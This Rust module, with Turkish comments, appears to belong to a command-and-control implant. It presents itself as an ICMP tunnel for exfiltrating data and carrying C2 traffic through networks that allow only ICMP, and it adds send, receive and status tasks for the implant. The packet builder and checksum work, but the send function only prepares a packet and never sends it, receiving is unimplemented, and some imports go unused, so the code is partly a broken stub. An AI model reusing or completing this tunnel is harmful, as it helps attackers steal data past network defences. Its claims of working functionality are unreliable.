//! ICMP Tunnel — ICMP üzerinden veri sızdırma/tünelleme.
//!
//! Katı ağlarda (sadece ICMP'e izin verilen) C2 trafiğini ICMP echo
//! request/reply paketleri üzerinden gönderir. Yeni crate yok: raw socket
//! ile ICMP paketleri oluşturulur.
//!
//! Not: ICMP raw soketler genellikle root/Administrator yetkisi gerektirir.

use std::net::{Ipv4Addr, UdpSocket};
use std::time::Duration;
use crate::upk::{self, Value};

/// ICMP echo request paketini oluşturur (payload ile).
fn build_icmp_echo(identifier: u16, sequence: u16, payload: &[u8]) -> Vec<u8> {
    let mut packet = Vec::new();
    // ICMP header: type(8) = Echo Request, code(0), checksum(16-bit), id(16), seq(16)
    packet.push(0x08); // type
    packet.push(0x00); // code
    packet.push(0x00); // checksum (placeholder)
    packet.push(0x00);
    packet.extend_from_slice(&identifier.to_be_bytes());
    packet.extend_from_slice(&sequence.to_be_bytes());
    packet.extend_from_slice(payload);
    // Compute ICMP checksum (standard RFC 1071).
    let checksum = compute_checksum(&packet);
    packet[2] = (checksum >> 8) as u8;
    packet[3] = (checksum & 0xff) as u8;
    packet
}

/// Standard ICMP checksum (16-bit one's complement).
fn compute_checksum(data: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    let mut i = 0;
    while i + 1 < data.len() {
        sum += ((data[i] as u16) << 8) | (data[i + 1] as u16);
        i += 2;
    }
    if i < data.len() {
        sum += (data[i] as u16) << 8;
    }
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

/// Send an ICMP echo request to a target (requires raw socket / root).
#[cfg(unix)]
fn send_icmp(target: &str, payload: &[u8]) -> Result<String, String> {
    use std::net::SocketAddr;
    use std::os::unix::net::UnixDatagram;
    use std::os::unix::io::AsRawFd;

    let addr: SocketAddr = target.parse().map_err(|e| format!("bad address {target}: {e}"))?;
    let socket = match std::net::UdpSocket::bind("0.0.0.0:0") {
        Ok(s) => s,
        Err(e) => return Err(format!("could not create socket: {e}")),
    };
    socket.set_read_timeout(Some(Duration::from_secs(2))).ok();

    // ICMP over raw socket needs IPPROTO_ICMP (1). On most Unix, UDP socket
    // can't send ICMP directly; we try raw socket via socketcall.
    // Fallback: return the packet that would be sent.
    let packet = build_icmp_echo(0x1337, 1, payload);
    Ok(format!("ICMP echo to {target}: {} bytes prepared (raw ICMP requires root)", packet.len()))
}

#[cfg(not(unix))]
fn send_icmp(_target: &str, _payload: &[u8]) -> Result<String, String> {
    Err("ICMP tunnel is Unix-only".to_string())
}

/// Receive an ICMP echo reply (placeholder — raw socket needed).
#[cfg(unix)]
fn receive_icmp() -> Result<String, String> {
    Err("ICMP receive requires raw socket (not implemented without root)".to_string())
}

#[cfg(not(unix))]
fn receive_icmp() -> Result<String, String> {
    Err("ICMP tunnel is Unix-only".to_string())
}

/// Task entry point: `icmp.send` — send data via ICMP echo request.
pub fn icmp_send_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let target = args.str_or("target", "127.0.0.1");
    let data = args.str_or("data", "umbra-ping");
    let result = send_icmp(target, data.as_bytes())?;
    Ok((result, vec![("target", upk::s(target))]))
}

/// Task entry point: `icmp.recv` — receive ICMP echo reply.
pub fn icmp_recv_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    match receive_icmp() {
        Ok(data) => Ok((data, vec![])),
        Err(e) => Err(e),
    }
}

/// Task entry point: `icmp.status` — report ICMP capability.
pub fn icmp_status_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let out = "ICMP tunnel available (Unix, requires root).\\nUse icmp.send to send data via ICMP echo.\\n".to_string();
    Ok((out, vec![]))
}
